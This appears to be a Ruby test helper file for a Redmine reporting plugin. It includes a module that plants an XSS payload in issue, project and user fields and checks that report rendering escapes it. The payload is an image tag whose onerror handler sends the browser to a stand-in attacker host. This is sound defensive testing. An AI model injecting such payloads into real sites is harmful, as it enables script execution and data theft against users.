require File.expand_path(File.dirname(__FILE__) + '/../../../test/test_helper')

def redmine_reporter_dashboards_fixtures_directory
  Redmine::Plugin.find(:redmine_reporter_dashboards).directory + '/test/fixtures/'
end

def compatible_request(type, action, parameters = {})
  send(type, action, params: parameters)
end

def compatible_xhr_request(type, action, parameters = {})
  send(type, action, params: parameters, xhr: true)
end

# ---------------------------------------------------------------------------
# NOTHING IN THIS SUITE ASKS ABOUT redmine_reporter'S CLASSES ANY MORE (T-26a).
#
# `skip_unless_reporter_report_templates_load` and `reporter_report_template_load_error`
# lived here. They guarded the tests whose subject was a report widget, back when those
# resolved the base plugin's `IssueListReportTemplate` — undefined on a standalone install
# and unloadable on Redmine 7.0 even where the plugin IS installed, because its `enum` uses
# the keyword form Rails 8.0 removed.
#
# Both surfaces are this plugin's own now, so those tests run on every branch of the matrix
# instead of skipping on exactly the standalone configuration FR-01 is about, and the skip
# inventory (G10) shrank rather than being rewritten. `ReporterReportTemplates` — the module
# they read their class list from — went with them.

# ReporterProjectTab::MAX_SETTINGS_BYTES lowered for the block. A test whose precondition is a
# row ALREADY over the limit cannot use the real 64 KiB one on MySQL/MariaDB, whose TEXT
# column holds 65 535 bytes, so `update_column` raised before the test began.
def with_settings_limit(bytes)
  previous = ReporterProjectTab::MAX_SETTINGS_BYTES
  ReporterProjectTab.send(:remove_const, :MAX_SETTINGS_BYTES)
  ReporterProjectTab.const_set(:MAX_SETTINGS_BYTES, bytes)
  yield
ensure
  ReporterProjectTab.send(:remove_const, :MAX_SETTINGS_BYTES)
  ReporterProjectTab.const_set(:MAX_SETTINGS_BYTES, previous)
end

# ESCAPE BY DEFAULT (2026-12-12). One payload per path, the coordinator's measured one: an
# image whose `onerror` navigates the frame to an outside host. Every render path has a test
# that puts it in ticket data, renders through that path, and asserts the document that
# reaches the reader (the frame's `srcdoc`, the HTML a PDF engine is handed) carries it as
# text. RED on a96e0a8, where each of them found the element verbatim.
module EscapeByDefaultPayload
  PAYLOAD = %(<img src=x onerror="location='http://evil.example/?d='+1">)
  ESCAPED = ERB::Util.html_escape(PAYLOAD).to_str
  # Prints every field the defect names: subject, description, the last note, a custom field
  # value, the project name and the author name, from the scope the report receives.
  TEMPLATE = '{% for issue in issues %}<p class="s">{{ issue.subject }}</p>' \
             '<p class="d">{{ issue.description }}</p>' \
             '{% for j in issue.journals.all %}<p class="n">{{ j.notes }}</p>{% endfor %}' \
             '<p class="p">{{ issue.project.name }}</p><p class="a">{{ issue.author.name }}</p>' \
             '{% endfor %}<p class="t">{{ project.name }}</p>'

  # Writes the payload into issue 1's subject, description and a note, project 1's name and
  # jsmith's last name. Columns, not `save!`: Redmine validates a project name's length and
  # this is about what reaches the document, not about what the form accepts.
  def plant_escape_payload
    grant_issue_description_where_it_exists
    issue = Issue.find(1)
    issue.update_columns(subject: PAYLOAD, description: PAYLOAD)
    Journal.create!(journalized: issue, user: User.find(2), notes: PAYLOAD)
    Project.find(1).update_column(:name, PAYLOAD)
    User.find(2).update_column(:lastname, PAYLOAD)
  end

  # `redmine_view_issue_description`, where installed, makes `issue.description` nil for a role
  # without its permission, and no fixture role has it: the description would print as nothing
  # and prove nothing about escaping (the coordinator's run with the GEOxyz plugins, 2026-12-12).
  # Granted where the permission exists, as the link-bridge test does; on plain Redmine this does
  # nothing. These tests run in a transaction, which takes the grant back.
  def grant_issue_description_where_it_exists
    return unless Redmine::AccessControl.permission(:view_issue_description)

    [Role.find(1), Role.find(2), Role.anonymous, Role.non_member].each do |role|
      role.add_permission!(:view_issue_description) unless role.has_permission?(:view_issue_description)
    end
  end

  # The document as the reader's browser parses it: Rails escapes the `srcdoc` attribute once,
  # Nokogiri undoes exactly that, and what is left is the report's own HTML.
  def assert_payload_is_text(document, where)
    assert_includes document, ESCAPED, "#{where}: the payload must be printed, as text"
    refute_includes document, '<img src=x', "#{where}: the payload became an element"
    refute_includes document, 'onerror="location', "#{where}: the handler reached the markup"
  end
end
